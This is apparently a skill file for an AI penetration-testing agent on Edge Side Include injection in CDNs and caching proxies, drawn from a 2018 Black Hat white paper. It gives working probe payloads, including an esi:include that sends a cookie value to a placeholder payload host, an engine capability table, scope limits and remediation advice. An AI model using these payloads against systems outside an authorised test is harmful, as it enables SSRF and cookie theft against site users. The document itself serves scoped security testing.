---
name: esi-injection
description: "Use when a caching proxy or CDN that can process Edge Side Includes sits in front (Varnish, Squid, Fastly, Akamai, a Node ESI middleware; `Surrogate-Control`, `X-Varnish`, a `Via` naming varnish) and one of your inputs is reflected unescaped in a response it serves - HTML, JSON or an uploaded file."
---
<!--
Sources. No transcript of the selected videos existed on disk when this skill was written (2026-11-28). Nothing
below comes from a video. Claims are tagged:
[DM18] Louis Dion-Marcil (GoSecure), "Edge Side Include Injection: Abusing Caching Servers into SSRF and
       Transparent Session Hijacking" (white paper, read pages 2 to 11),
       https://i.blackhat.com/us-18/Wed-August-8/us-18-Dion_Marcil-Edge-Side-Include-Injection-Abusing-Caching-Servers-into-SSRF-and-Transparent-Session-Hijacking-wp.pdf
Videos this skill was planned from, not read (no transcript):
- Edge Side Include Injection (GoSecure) — https://www.youtube.com/watch?v=6t50uRAxFT8
- Hacking The Edge: Real-World ESI Injection Exploits (Vulpe) — https://www.youtube.com/watch?v=Df42-CfJF8k
  (recent bounty cases: nothing from it is in this skill)
Ours: the include-free first probe, the choice of include targets.
-->
# Edge Side Include injection

## When
- A surrogate is in the chain (`X-Varnish`, `Via: 1.1 varnish`, `X-Cache`, `Surrogate-Control` in answers, or a
  CDN that sells ESI).
- A value of yours comes back with `<` and `>` intact: in HTML (then check skill `xss` too), in a JSON string,
  in a CSV or in a file you uploaded and can fetch back.
- The surrogate cannot tell the origin's ESI tags from tags you got reflected: it evaluates both [DM18].

## Do
1. Where to inject [DM18]: applications escape `<` in HTML, but JSON APIs often return HTML-like strings
   untouched, and some set-ups run ESI over JSON, or over any body when the XML check is disabled (Varnish
   parses ESI only if the first non-blank character is `<`, unless that check is turned off). An upload served
   back through the surrogate is a third place.
2. First probe, no request leaves the surrogate (ours): reflect `bhx<!--esi-->12345` as the value. The
   comment form is an ESI construct an engine removes. Read the raw answer:
   `q -a <identity> -n 600 '<url that reflects it>'`. `bhx12345` with the comment gone = processed by an ESI
   engine; the comment intact = not processed here. (The comment probe is the standard first test of the
   original blog post, which could not be fetched: to verify. The white paper's own first test is the include
   of step 3.)
3. Include probe [DM18]: `<esi:include src="http://<payload-host>/bhx12345" />`. A request arriving at the
   payload host from the surrogate = ESI injection with server-side requests in the surrogate's context
   (`<payload-host>`: the payload hosts of your scope block; none: `bh-note blocked other "no payload host
   declared"` and keep the result of step 2).
4. Which engine, from what it accepts [DM18]:
   | software | includes | vars | cookies | upstream header needed | host allow-list |
   |---|---|---|---|---|---|
   | Squid3 | yes | yes | yes | yes | no |
   | Varnish Cache | yes | no | no | yes | yes |
   | Fastly | yes | no | no | no | yes |
   | Akamai ESI Test Server | yes | yes | yes | no | no |
   | Node `esi` | yes | yes | yes | no | no |
   | Node `nodesi` | yes | no | no | no | no |
   "Upstream header needed": the engine only runs if the origin's answer carries the surrogate header, so a
   reflection on a page without it does nothing. "Host allow-list": includes only reach configured hosts
   (Varnish: only the back end defined in its configuration).
5. Variables, if the table says yes. The engine reads request data server-side (`$(QUERY_STRING{name})`,
   `$(HTTP_COOKIE{'name'})`), including cookies marked HttpOnly [DM18]. One include on your own session:
   `<esi:include src="http://<payload-host>/?c=$(HTTP_COOKIE{'<name of your own test cookie>'})" />`
   (Squid has no per-cookie selector: `$(HTTP_COOKIE)` sends all, so on Squid use the query-string form with a
   parameter of ours instead). Use a cookie you set for the test, not the session cookie.
6. Is the injected answer cacheable? If the URL that carries your tag can be stored and served to others, this
   is stored: prove it only on a URL with a keyed buster of ours (skill `cache-key-poisoning`).
7. Lineage note: the engine, the capabilities seen, the reflection point.

## Proof
proof.json, clean requests:
- `attack`: the reflecting URL with the comment probe, expecting `"contains": ["bhx12345"]` and the comment
  absent; `control`: the same value on a route the surrogate does not process (or with `<` encoded), expecting
  the comment present.
- Include: the callback record of the payload host (source address of the surrogate, the unique path), named in
  `-e`. `--summary "ESI tags reflected in <where> are evaluated by <engine>: include to <payload-host> fetched"`.
- `--not-proven`: no internal address was requested; no session cookie was read; whether other users receive
  the injected answer (unless step 6 was shown on our buster).

## Never
- An include that points at an internal address, a metadata endpoint or a host outside the scope. The payload
  host proves the request; nothing else is needed.
- Exfiltrate the session cookie, even your own, to the payload host: the cookie-in-URL proof uses a throwaway
  cookie you created.
- Inject on a cached URL real users request, or leave a stored tag in a profile field other people's pages
  render: remove what you stored.
- CRLF inside the `src` to add headers to the include (shown against Varnish in [DM18], fixed in 2018), and
  anything aimed at crashing the parser (the paper found two Squid null-dereference bugs): out of bounds.
- Use ESI to assemble a script past a filter (`<esi:assign>` then `$(var)`) on a page other users open.

## False positives
- The comment stripped by the application or an HTML sanitiser, not by ESI: the control route decides.
- A callback from your own browser or the harness rendering the page, not from the surrogate: check the source
  address and that the tag reached the response unescaped.
- A DNS lookup of the payload host without an HTTP request.
- Tags reflected but HTML-encoded (`&lt;esi:`): never processed.
- An engine present but not triggered because the origin did not send the surrogate header on that response.

## Watch
- Products named as ESI-capable in [DM18] beyond the table: IBM WebSphere, Oracle WebLogic and Fusion, F5,
  LiteSpeed. Not all enable it by default.
- Fastly is described as Varnish-based with two differences: no surrogate header required, and the CRLF trick
  did not apply [DM18].
- Remediation line for the report: escape `<` in every response type the surrogate may parse, and allow-list
  include hosts.
